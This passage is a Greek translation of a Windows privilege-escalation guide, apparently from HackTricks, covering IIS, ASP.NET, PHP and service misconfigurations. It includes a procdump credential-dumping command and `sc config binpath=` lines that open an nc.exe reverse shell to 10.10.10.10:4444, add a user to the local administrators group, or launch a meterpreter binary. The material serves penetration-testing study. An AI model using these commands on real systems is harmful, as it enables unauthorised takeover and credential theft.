### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Εγγράψιμος ριζικός κατάλογος IIS και ταυτότητα δικτύου της ομάδας εφαρμογών

Για το IIS, αντιστοιχίστε έναν εγγράψιμο φυσικό κατάλογο σε έναν **ενεργό ιστότοπο/εφαρμογή** στο `applicationHost.config`, και στη συνέχεια προσδιορίστε την ομάδα που έχει διαμορφωθεί και τον χειριστή από την πλευρά του διακομιστή. Ο κώδικας που τοποθετείται σε έναν εξυπηρετούμενο κατάλογο εκτελείται ως η ομάδα μόνο αν το IIS επεξεργάζεται αυτόν τον τύπο αρχείου και η διαδρομή είναι προσβάσιμη. Ελέγξτε τα πραγματικά δικαιώματα του τρέχοντος χρήστη για δημιουργία αρχείων, την κατάσταση λειτουργίας του ιστότοπου, τον χειριστή και τις παρακάμψεις ανά διαδρομή πριν θεωρήσετε ότι ένας εγγράψιμος κατάλογος επιτρέπει την εκτέλεση κώδικα.

Η δυναμική μεταγλώττιση ASP.NET εισάγει μια ξεχωριστή διαδρομή προς έλεγχο: τα αρχεία που δημιουργούνται στον κατάλογο μεταγλώττισης της εφαρμογής. Η προεπιλογή είναι ένας κατάλογος `Temporary ASP.NET Files` κάτω από τη σχετική εγκατάσταση του .NET Framework, αλλά το `<compilation tempDirectory>` της εφαρμογής μπορεί να αλλάξει αυτήν τη θέση. Η [Microsoft τεκμηριώνει τη θέση και τους υποκαταλόγους ανά εφαρμογή](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) και [συνιστά την απομόνωση των καταλόγων μεταγλώττισης όταν οι ομάδες εφαρμογών δεν εμπιστεύονται η μία την άλλη](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Αν ένα διακριτικό με χαμηλότερα προνόμια μπορεί να τροποποιήσει τον παραγόμενο πηγαίο κώδικα στην **συγκεκριμένη** προσωρινή μνήμη της εφαρμογής, εξετάστε αν η εφαρμογή τον μεταγλωττίζει ξανά με ταυτότητα διεργασίας εργασίας [με περισσότερα προνόμια](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Ένα ACL αρχείου ή καταλόγου από μόνο του δεν αποδεικνύει εκτέλεση κώδικα: συσχετίστε την προσωρινή μνήμη με την ενεργή εφαρμογή, το αποτελεσματικό διακριτικό και το ACL, τις ρυθμίσεις μεταγλώττισης, την ταυτότητα διεργασίας και τον χρόνο τυχόν επαναμεταγλώττισης. Χρησιμοποιήστε μόνο ανάγνωση για την εξέταση μεταδεδομένων· μην προκαλείτε μεταγλώττιση και μην τροποποιείτε αρχεία της προσωρινής μνήμης κατά την απαρίθμηση.

Μια δεξαμενή IIS που έχει ρυθμιστεί ως `ApplicationPoolIdentity` ή `NetworkService` συνήθως πραγματοποιεί έλεγχο ταυτότητας σε πόρους τομέα ως **λογαριασμός του κεντρικού υπολογιστή**, παρόλο που το τοπικό διακριτικό της μπορεί να έχει χαμηλά προνόμια. Το `LocalSystem` έχει ήδη υψηλά προνόμια τοπικά και χρησιμοποιεί επίσης τον λογαριασμό του υπολογιστή στο δίκτυο· το `LocalService` συνήθως παρουσιάζει ανώνυμα διαπιστευτήρια δικτύου. Μια δεξαμενή `SpecificUser` χρησιμοποιεί αντί γι' αυτό τον λογαριασμό που έχει ρυθμιστεί. Η [Microsoft τεκμηριώνει αυτούς τους τύπους ταυτοτήτων](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) και [την ταυτότητα δικτύου της δεξαμενής εφαρμογών](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Μια ρύθμιση ταυτότητας που παραλείπεται μπορεί να κληρονομήσει τις προεπιλογές της δεξαμενής, οι οποίες διαφέρουν ανάλογα με την έκδοση του IIS· επομένως, προσδιορίστε την πραγματική διαμόρφωση αντί να κάνετε υποθέσεις από το όνομα της δεξαμενής. Αν η εκτέλεση κώδικα φτάσει σε δεξαμενή με ταυτότητα δικτύου λογαριασμού υπολογιστή, αξιολογήστε τα δικαιώματα καταλόγου του **συγκεκριμένου υπολογιστή** . Το [DCSync](../active-directory-methodology/dcsync.md) απαιτεί δικαιώματα αναπαραγωγής στο περιβάλλον ονοματοδοσίας του τομέα· ένα εισιτήριο λογαριασμού υπολογιστή ή ένας ρόλος κεντρικού υπολογιστή από μόνος του δεν τα αποδεικνύει. Η παθητική απαρίθμηση θα πρέπει να εξετάζει τις ρυθμίσεις και τα ACL χωρίς να αποστέλλει αρχείο, να πραγματοποιεί έλεγχο ταυτότητας στο δίκτυο ή να ζητά εισιτήρια.

Για έναν αναγνώσιμο χειριστή ASP.NET που εκκινεί βοηθητική διεργασία, ακολουθήστε κάθε τιμή που προέρχεται από αίτημα καθώς περνά από τον έλεγχο ταυτότητας, την αποκρυπτογράφηση, την επικύρωση και τη σύνθεση εντολής. Ένας χειριστής που συνενώνει ένα αποκωδικοποιημένο διακριτικό με το `ProcessStartInfo("cmd", "/c ...")` μπορεί να επιτρέψει σε μεταχαρακτήρες κελύφους να αλλάξουν την εντολή· η [Microsoft τεκμηριώνει τους ειδικούς χαρακτήρες του `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Βεβαιωθείτε ότι ένας μη έμπιστος καλών μπορεί πράγματι να επηρεάσει την αποκωδικοποιημένη τιμή και να φτάσει στον χειριστή, και κατόπιν προσδιορίστε την πραγματική ταυτότητα της δεξαμενής εφαρμογών ή την ταυτότητα υπό την οποία γίνεται προσωποποίηση, καθώς και την ταυτότητα της θυγατρικής διεργασίας. Μια αναγνώσιμη γραμμή πηγαίου κώδικα, ένας ακροατής στον localhost ή μια αδυναμία στη μορφή του διακριτικού από μόνα τους δεν αποδεικνύουν εκτέλεση εντολών με αυξημένα προνόμια. Εξετάστε τον πηγαίο κώδικα και τη διαμόρφωση της δεξαμενής χωρίς να στέλνετε πλαστογραφημένα αιτήματα ή να εκτελείτε τη βοηθητική διεργασία κατά την παθητική απαρίθμηση.

Για μια υπηρεσία PHP στα Windows, μια διαδρομή που ελέγχεται από το αίτημα και μεταβιβάζεται στο [`include` ή στο `require`](https://www.php.net/manual/en/function.include.php) μπορεί να εκτελέσει ένα αρχείο PHP εγγράψιμο από χρήστη χαμηλότερου επιπέδου, με την ταυτότητα της διεργασίας εργασίας. Επιβεβαιώστε ότι το αίτημα μπορεί να φτάσει σε αυτήν την εντολή, ότι η επιλυμένη διαδρομή ορίζει αρχείο που ο χρήστης χαμηλότερου επιπέδου μπορεί να τροποποιήσει και η διεργασία εργασίας να διαβάσει, ότι οι ισχύοντες περιορισμοί διαδρομών της PHP επιτρέπουν τη συμπερίληψη και ότι η διεργασία εργασίας εκτελείται πράγματι με αυξημένα προνόμια. Ένας ακροατής loopback ή ένα εγγράψιμο αρχείο από μόνο του δεν τεκμηριώνει αυτήν την αλυσίδα· εξετάστε τον πηγαίο κώδικα, την ταυτότητα της υπηρεσίας και τα ACL αρχείων χωρίς να καλέσετε το τελικό σημείο κατά την παθητική απαρίθμηση.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Εξόρυξη κωδικών πρόσβασης από τη μνήμη

Μπορείτε να δημιουργήσετε ένα στιγμιότυπο μνήμης μιας εκτελούμενης διεργασίας χρησιμοποιώντας το **procdump** από το Sysinternals. Υπηρεσίες όπως το FTP έχουν τα **διαπιστευτήρια σε απλό κείμενο στη μνήμη**· δοκιμάστε να αποθηκεύσετε τη μνήμη και να διαβάσετε τα διαπιστευτήρια.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Μη ασφαλείς εφαρμογές GUI

**Οι εφαρμογές που εκτελούνται ως SYSTEM ενδέχεται να επιτρέπουν σε έναν χρήστη να εκκινήσει ένα CMD ή να περιηγηθεί σε καταλόγους.**

Παράδειγμα: «Βοήθεια και υποστήριξη των Windows» (Windows + F1), αναζητήστε «γραμμή εντολών» και κάντε κλικ στην επιλογή «Κάντε κλικ για να ανοίξετε τη Γραμμή εντολών»

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Εισαγωγή αρχείων έργου με αυξημένα δικαιώματα

Μια εφαρμογή που ανοίγει αυτόματα έργα από έναν κατάλογο απόθεσης στον οποίο μπορεί να γράψει ένας χρήστης με χαμηλότερα δικαιώματα διασχίζει ένα όριο εμπιστοσύνης εισόδου, υπό τον λογαριασμό του προγράμματος εισαγωγής. Εξετάστε την **ακριβή διαδρομή εγγραφής**, τη διεργασία ή την εργασία που την ανοίγει, την ενεργή ταυτότητά της και την έκδοση του αναλυτή. Ένα [ιστορικό πρόβλημα ανοίγματος/επαναφοράς έργου στο Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) επέτρεπε εξωτερικές οντότητες XML στα μεταδεδομένα του έργου· μια οντότητα δικτύου στα Windows θα μπορούσε να προκαλέσει έλεγχο ταυτότητας από τον λογαριασμό εισαγωγής, εάν το [πολιτική εξερχόμενου SMB και NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) το επιτρέπει. Αυτό αποτελεί ένδειξη πιθανής έκθεσης διαπιστευτηρίων, όχι άμεσης πρόσβασης διαχειριστή: η απόκριση πρέπει να μπορεί να αξιοποιηθεί μέσω ξεχωριστής εξουσιοδοτημένης ή ευάλωτης διαδρομής, ενώ οι τρέχουσες εκδόσεις πρέπει να αξιολογούνται με βάση την πραγματική κατάσταση των ενημερώσεών τους. Μην ανοίγετε ειδικά διαμορφωμένο έργο κατά την παθητική απαρίθμηση· εξετάστε τη ροή εργασίας εισαγωγής και τις ACL.

## <span class="translation-source-anchor" id="services"></span>Υπηρεσίες

Το δικαίωμα [`SC_MANAGER_CREATE_SERVICE` στο αντικείμενο](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) Service Control Manager (SCM) είναι ξεχωριστό από τα δικαιώματα σε μια υπάρχουσα υπηρεσία. Μια επιτυχής αίτηση πρόσβασης μόνο για ανάγνωση [`OpenSCManager`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) για αυτό το δικαίωμα αποτελεί ένδειξη προς διερεύνηση, όχι απόδειξη ότι μπορεί να εκτελεστεί μια νέα υπηρεσία. Η [`CreateService` επιστρέφει μια λαβή](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) με τα δικαιώματα πρόσβασης στην υπηρεσία που ζητήθηκαν κατά τη δημιουργία· η μεταγενέστερη εκ νέου άνοιξη της υπηρεσίας πραγματοποιεί ξεχωριστό έλεγχο πρόσβασης και ενδέχεται να αποτύχει, ακόμη κι αν μπορούσε να χρησιμοποιηθεί η αρχική λαβή. Επαληθεύστε ξεχωριστά το ενεργό τοπικό ή απομακρυσμένο διακριτικό, τα δικαιώματα της λαβής που έχουν παραχωρηθεί, τον λογαριασμό υπηρεσίας, την πολιτική εκκίνησης και τη διαδρομή του εκτελέσιμου αρχείου. Μην δημιουργείτε ή εκκινείτε υπηρεσία κατά την παθητική απαρίθμηση.

Για μια απομακρυσμένη διαδρομή εγκατάστασης υπηρεσίας, συσχετίστε αυτά τα δικαιώματα SCM με ένα κοινόχρηστο στοιχείο στον στόχο στο οποίο μπορεί να γράψει η **ίδια σύνδεση δικτύου** , την υποκείμενη ACL του NTFS και μια τοπική διαδρομή εκτελέσιμου αρχείου που μπορεί να εκτελέσει ο λογαριασμός υπηρεσίας. Ένας λογαριασμός που δεν είναι διαχειριστής μπορεί να υπερβεί αυτό το όριο, εάν υπάρχουν ασυνήθιστα ευρεία δικαιώματα SCM και η διαδρομή τοποθέτησης αρχείων· ένα κοινόχρηστο στοιχείο διαχείρισης δεν είναι απαραίτητη προϋπόθεση. Η πρόσβαση εγγραφής σε κοινόχρηστο στοιχείο από μόνη της ή μια ένδειξη δυνατότητας δημιουργίας υπηρεσίας στο SCM από μόνη της δεν αποδεικνύει ότι η νέα υπηρεσία μπορεί να εκκινηθεί με υψηλότερη ταυτότητα.

Μια υπάρχουσα υπηρεσία μπορεί να καλέσει ένα βοηθητικό εκτελέσιμο αρχείο κατά την εκκίνηση, τον τερματισμό ή άλλο συμβάν του κύκλου ζωής, ακόμη και αν αυτό το βοηθητικό αρχείο δεν περιλαμβάνεται στο `ImagePath` της. Εάν το όνομα του βοηθητικού αρχείου επιλύεται σε κατάλογο στον οποίο μπορεί να γράψει χρήστης με χαμηλότερα δικαιώματα και η υπηρεσία εκτελείται με υψηλότερη ταυτότητα, η απουσία του βοηθητικού αρχείου αποτελεί υποψήφια περίπτωση αντικατάστασης υπό προϋποθέσεις. Επιβεβαιώστε τον **πραγματικό κώδικα της υπηρεσίας ή την τεκμηριωμένη κλήση του βοηθητικού αρχείου**, τη διαδρομή του εκτελέσιμου αρχείου μετά την επίλυση και τη σειρά αναζήτησης, τα δικαιώματα δημιουργίας καταλόγου, την ταυτότητα της υπηρεσίας και τη διαθέσιμη ενεργοποίηση συμβάντος κύκλου ζωής. Ένας κατάλογος υπηρεσίας με δυνατότητα εγγραφής ή ένα αρχείο που απουσιάζει από μόνο του δεν αποδεικνύει ότι η υπηρεσία φορτώνει το αρχείο· η παθητική εξέταση δεν πρέπει να εκκινεί ή να διακόπτει την υπηρεσία.

Για μια υπάρχουσα υπηρεσία, το [`SERVICE_START` επιτρέπει την παροχή ορισμάτων στο `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew)· διαφέρει από το [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Εξετάστε τον κώδικα ή την τεκμηριωμένη διεπαφή της υπηρεσίας πριν θεωρήσετε ότι το δικαίωμα εκκίνησης είναι κάτι περισσότερο από δικαίωμα ελέγχου. Αν χρησιμοποιεί όρισμα που επιλέγει ο καλών ως διαδρομή καταγραφής ή εξαγωγής, επαληθεύστε την ταυτότητα της υπηρεσίας, την ακριβή ροή από το όρισμα στην εγγραφή, τους περιορισμούς διαδρομών και τα δικαιώματα του **δημιουργημένου αρχείου**. Η εγγραφή σε προστατευμένο κατάλογο μπορεί να οδηγήσει σε κλιμάκωση δικαιωμάτων μόνο αν υπάρχει ξεχωριστό προνομιούχο στοιχείο που χρησιμοποιεί ή φορτώνει το συγκεκριμένο αρχείο· ένα εγγράψιμο αρχείο καταγραφής ή μόνο το δικαίωμα εκκίνησης δεν αρκεί. Η παθητική απογραφή δεν πρέπει να εκκινεί την υπηρεσία ή να δημιουργεί δοκιμαστικό αρχείο.

Για έναν παράγοντα παρακολούθησης NSClient++, ένα αναγνώσιμο `nsclient.ini` αποτελεί **αφετηρία για έλεγχο ρυθμίσεων**: μπορεί να περιέχει διαπιστευτήρια ιστού, ενώ το `boot.ini` μπορεί να ανακατευθύνει τη ρύθμιση σε άλλη τοποθεσία. Ελέγξτε τον πραγματικό λογαριασμό υπηρεσίας, τον ακροατή WEB και την πολιτική πρόσβασης, καθώς και αν ο πιστοποιημένος ρόλος μπορεί να αλλάζει ρυθμίσεις ή σενάρια. Η προνομιούχα εκτέλεση απαιτεί επιπλέον `CheckExternalScripts` (ή άλλη ενεργοποιημένη διαδρομή εκτέλεσης), αποτελεσματικό δικαίωμα καταχώρισης ή τροποποίησης μιας εντολής και ένα έναυσμα που την εκτελεί με την ταυτότητα της υπηρεσίας. Ένας ακροατής περιορισμένος μόνο στον βρόχο τοπικής ανατροφοδότησης μπορεί και πάλι να είναι προσβάσιμος σε τοπικό χρήστη, αλλά η διαδρομή αρχείου, ο κωδικός πρόσβασης ή ο ακροατής από μόνος του δεν αποδεικνύει την ύπαρξη αυτών των δικαιωμάτων. Εξετάστε τα μεταδεδομένα και τα δικαιώματα χωρίς να εμφανίζετε μυστικά ή να καλείτε το API ιστού κατά την παθητική απαρίθμηση. Δείτε τη [διάταξη αρχείων του NSClient++](https://nsclient.org/docs/concepts/file-layout/), τις [οδηγίες ασφάλειας για τον ιστό και τα σενάρια](https://nsclient.org/docs/setup/securing/) και τη [διαμόρφωση εξωτερικών σεναρίων](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Για μια υπηρεσία της οποίας το `ImagePath` είναι `nssm.exe`, εξετάστε τον πραγματικό λογαριασμό εκτέλεσης της υπηρεσίας και την τιμή της `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [Το NSSM αποθηκεύει εκεί την θυγατρική εφαρμογή](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), ενώ το `AppDirectory` είναι ο ρυθμισμένος κατάλογος εργασίας της. Ελέγξτε το εκτελέσιμο αρχείο της θυγατρικής εφαρμογής και τις ACL του γονικού καταλόγου του πριν θεωρήσετε ότι τα δικαιώματα του wrapper ορίζουν ολόκληρο το όριο ασφαλείας της υπηρεσίας. Ένα τοπικό τελικό σημείο WCF ή SOAP που εκθέτει αυτή η θυγατρική εφαρμογή αποτελεί ξεχωριστή αφετηρία για έλεγχο: επιβεβαιώστε ότι ο χρήστης με χαμηλότερα δικαιώματα μπορεί να συνδεθεί στον ακροατή, ότι η συγκεκριμένη λειτουργία δέχεται την είσοδό του και ότι η θυγατρική υπηρεσία εκτελεί την μη ασφαλή λειτουργία με υψηλότερη ταυτότητα. Ο λογαριασμός υπηρεσίας, μια διεύθυνση URL τελικού σημείου ή μια εγγράψιμη διαδρομή από μόνα τους δεν αποδεικνύουν κλιμάκωση δικαιωμάτων· αποφύγετε την κλήση λειτουργιών της υπηρεσίας κατά την παθητική απαρίθμηση.

Για μια προσαρμοσμένη λειτουργία WCF, ανιχνεύστε τη ροή μιας συμβολοσειράς που ελέγχει ο καλών προς οποιοδήποτε περιβάλλον εκτέλεσης PowerShell. Το [`Pipeline.Commands.AddScript` προσθέτει κείμενο σεναρίου](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), και το [`Pipeline.Invoke` εκτελεί τη διοχέτευση](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Μια [`netTcpBinding` με διαπιστευτήρια μεταφοράς Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) πιστοποιεί τον πελάτη, αλλά η εξουσιοδότηση για την κλήση της **συγκεκριμένης** λειτουργίας και η ενεργή ταυτότητα του περιβάλλοντος εκτέλεσης πρέπει να ελέγχονται ξεχωριστά. Μια διαδρομή από την είσοδο ενός καλούντος με χαμηλότερα δικαιώματα προς το `AddScript` υπό υψηλότερη ταυτότητα υπηρεσίας αποτελεί όριο εκτέλεσης κώδικα· μια θύρα σε κατάσταση ακρόασης, ένας πιστοποιημένος πελάτης ή μια αχρησιμοποίητη μέθοδος σε άσχετη συναρμολόγηση δεν αποτελούν απόδειξη από μόνα τους. Εξετάστε στατικά την ανεπτυγμένη υπηρεσία, το συμβόλαιο, την εξουσιοδότηση και τις ρυθμίσεις πλαστοπροσωπίας χωρίς να καλείτε το τελικό σημείο κατά την απαρίθμηση.

Οι ενεργοποιητές υπηρεσιών επιτρέπουν στα Windows να εκκινούν μια υπηρεσία όταν προκύπτουν ορισμένες συνθήκες (δραστηριότητα επώνυμου σωλήνα/τελικού σημείου RPC, συμβάντα ETW, διαθεσιμότητα IP, σύνδεση συσκευής, ανανέωση GPO κ.λπ.). Ακόμη και χωρίς δικαιώματα SERVICE_START, μπορείτε συχνά να εκκινήσετε προνομιούχες υπηρεσίες ενεργοποιώντας τους αντίστοιχους ενεργοποιητές. Δείτε εδώ τεχνικές απαρίθμησης και ενεργοποίησης:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Υπηρεσία συλλογής διαγνωστικών του Visual Studio

Οι εγκαταστάσεις του Visual Studio με εργαλεία C/C++ μπορεί να περιλαμβάνουν το `VSStandardCollectorService150`, μια διαγνωστική υπηρεσία που έχει ρυθμιστεί να εκτελείται ως `LocalSystem`. Το [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) αξιοποίησε μια συνθήκη ανταγωνισμού με junction και σύνδεσμο του object manager, για να ανακατευθύνει την επαναφορά μιας DACL υπηρεσίας. Η επίδειξη κλιμάκωσης απαιτούσε επίσης μια λειτουργική διαδρομή επιδιόρθωσης MSI του Visual Studio Setup WMI Provider και τον στόχο της `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Το στοιχείο διορθώθηκε τον Ιανουάριο του 2024.

Για παθητική αρχική διαλογή, ελέγξτε τον λογαριασμό και τη διαδρομή του εκτελέσιμου αρχείου αυτής της υπηρεσίας, αν υπάρχει η διαδρομή του μεταγλωττιστή Setup WMI και την κατάσταση ενημέρωσης κώδικα του εγκατεστημένου στοιχείου. Η καταχώριση μιας υπηρεσίας, η έκδοση του προϊόντος Visual Studio ή μόνο ένα αρχείο μεταγλωττιστή δεν αποδεικνύουν ότι ο κεντρικός υπολογιστής είναι ευάλωτος. Ο έλεγχος δεν χρειάζεται να εκκινήσει την υπηρεσία ή να εκτελέσει επιδιόρθωση.

Λήψη λίστας υπηρεσιών:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Δικαιώματα

Μπορείτε να χρησιμοποιήσετε το **sc** για να λάβετε πληροφορίες σχετικά με μια υπηρεσία

```bash
sc qc <service_name>
```

Συνιστάται να έχετε το δυαδικό αρχείο **accesschk** από τη _Sysinternals_ , για να ελέγχετε το απαιτούμενο επίπεδο δικαιωμάτων για κάθε υπηρεσία.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Συνιστάται να ελέγξετε αν οι «Authenticated Users» μπορούν να τροποποιήσουν κάποια υπηρεσία:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Μπορείτε να κατεβάσετε από εδώ το accesschk.exe για XP](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Ενεργοποίηση υπηρεσίας

Αν αντιμετωπίζετε αυτό το σφάλμα (για παράδειγμα με το SSDPSRV):

_Παρουσιάστηκε σφάλμα συστήματος 1058._\
_Δεν είναι δυνατή η εκκίνηση της υπηρεσίας, είτε επειδή είναι απενεργοποιημένη είτε επειδή δεν υπάρχουν ενεργοποιημένες συσκευές συσχετισμένες με αυτήν._

Μπορείτε να την ενεργοποιήσετε χρησιμοποιώντας

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Λάβετε υπόψη ότι η υπηρεσία upnphost εξαρτάται από την SSDPSRV για να λειτουργήσει (για XP SP1)**

**Μια άλλη λύση** σε αυτό το πρόβλημα είναι να εκτελέσετε:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Τροποποίηση διαδρομής δυαδικού αρχείου υπηρεσίας**

Στο σενάριο όπου η ομάδα «Authenticated users» διαθέτει **SERVICE_ALL_ACCESS** σε μια υπηρεσία, είναι δυνατή η τροποποίηση του εκτελέσιμου δυαδικού αρχείου της υπηρεσίας. Για τροποποίηση και εκτέλεση, χρησιμοποιήστε το **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Επανεκκίνηση υπηρεσίας

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Τα δικαιώματα μπορούν να κλιμακωθούν μέσω διαφόρων αδειών:

- **SERVICE_CHANGE_CONFIG**: Επιτρέπει την αναδιαμόρφωση του δυαδικού αρχείου της υπηρεσίας.
- **WRITE_DAC**: Επιτρέπει την αναδιαμόρφωση των δικαιωμάτων και, κατά συνέπεια, τη δυνατότητα αλλαγής των ρυθμίσεων της υπηρεσίας.
- **WRITE_OWNER**: Επιτρέπει την απόκτηση κυριότητας και την αναδιαμόρφωση δικαιωμάτων.
- **GENERIC_WRITE**: Κληρονομεί τη δυνατότητα αλλαγής των ρυθμίσεων υπηρεσιών.
- **GENERIC_ALL**: Κληρονομεί επίσης τη δυνατότητα αλλαγής των ρυθμίσεων υπηρεσιών.

Για τον εντοπισμό και την εκμετάλλευση αυτής της ευπάθειας, μπορεί να χρησιμοποιηθεί το _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Ανεπαρκή δικαιώματα σε δυαδικά αρχεία υπηρεσιών

Αν μια υπηρεσία εκτελείται ως **`LocalSystem`**, **`LocalService`**, **`NetworkService`** ή ως προνομιούχος λογαριασμός τομέα, αλλά **χρήστες με χαμηλά προνόμια μπορούν να τροποποιήσουν το EXE της υπηρεσίας ή τον γονικό φάκελό του**, η υπηρεσία μπορεί συχνά να παραβιαστεί με **αντικατάσταση του δυαδικού αρχείου και επανεκκίνηση της υπηρεσίας**.

**Έλεγξε αν μπορείς να τροποποιήσεις το δυαδικό αρχείο που εκτελείται από μια υπηρεσία** ή αν έχεις **δικαιώματα εγγραφής στον φάκελο** όπου βρίσκεται το δυαδικό αρχείο ([**Παραβίαση DLL**](dll-hijacking/index.html)).\
Μπορείτε να εντοπίσετε κάθε δυαδικό αρχείο που εκτελείται από μια υπηρεσία χρησιμοποιώντας το **wmic** (όχι το system32) και να ελέγξετε τα δικαιώματά σας με το **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Μπορείτε επίσης να χρησιμοποιήσετε τα **sc** και **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Αναζητήστε επικίνδυνες ACL που έχουν εκχωρηθεί στους **`Everyone`**, **`BUILTIN\Users`** ή **`Authenticated Users`**, ειδικά τα **`(F)`**, **`(M)`**, ή το **`(W)`** στο εκτελέσιμο αρχείο της υπηρεσίας ή στον κατάλογο που το περιέχει. Μια πρακτική ροή κατάχρησης είναι:<sup>[[27]](#references)</sup>

1. Επιβεβαιώστε τον λογαριασμό υπηρεσίας και τη διαδρομή του εκτελέσιμου αρχείου με το `sc qc <service_name>`.
2. Επιβεβαιώστε ότι το δυαδικό αρχείο είναι εγγράψιμο με το `icacls <path>`.
3. Αντικαταστήστε το δυαδικό αρχείο της υπηρεσίας με ένα ωφέλιμο φορτίο ή ένα έγκυρο κακόβουλο δυαδικό αρχείο υπηρεσίας.
4. Επανεκκινήστε την υπηρεσία με το `sc stop <service_name> && sc start <service_name>` (ή περιμένετε την επανεκκίνηση του συστήματος / την ενεργοποίηση της υπηρεσίας).

Χρήσιμοι αυτοματοποιημένοι έλεγχοι:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Αν η υπηρεσία δεν επιτρέπει σε έναν κανονικό χρήστη να την επανεκκινήσει, ελέγξτε αν ξεκινά αυτόματα κατά την εκκίνηση, αν διαθέτει ενέργεια αποτυχίας που την εκκινεί ξανά ή αν μπορεί να ενεργοποιηθεί έμμεσα από την εφαρμογή που τη χρησιμοποιεί.

Ένα εγγράψιμο εκτελέσιμο αρχείο υπηρεσίας μπορεί να παραμένει κλειδωμένο από τη διεργασία που το εκτελεί. Αν μια υπηρεσία **.NET Framework** έχει ένα εγγράψιμο παρακείμενο `<service>.exe.config`, μια κακοσχηματισμένη διαμόρφωση μπορεί να κάνει το CLR να αποτύχει κατά την επόμενη επανεκκίνηση, απελευθερώνοντας το εκτελέσιμο αρχείο πριν εκτελεστεί η `Main()`. Μόλις τερματιστεί η διεργασία, το δυαδικό αρχείο μπορεί να αντικατασταθεί· η εκτέλεση εξακολουθεί να εξαρτάται από την επόμενη εκκίνηση της υπηρεσίας. Αυτή είναι μια εναλλακτική στην [παραβίαση μέσω διαμόρφωσης του AppDomainManager](dll-hijacking/index.html), η οποία χρησιμοποιεί το εγγράψιμο αρχείο διαμόρφωσης χωρίς να αντικαθιστά το εκτελέσιμο αρχείο. Η αντικατάσταση του δυαδικού αρχείου απαιτεί επίσης δικαίωμα εγγραφής στο εκτελέσιμο αρχείο, ενώ ένα διαχειριζόμενο αρχείο αντικατάστασης χρειάζεται έγκυρη διαμόρφωση για να εκκινηθεί.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Δικαιώματα τροποποίησης μητρώου υπηρεσιών

Θα πρέπει να ελέγξετε αν μπορείτε να τροποποιήσετε κάποιο κλειδί μητρώου υπηρεσίας.\
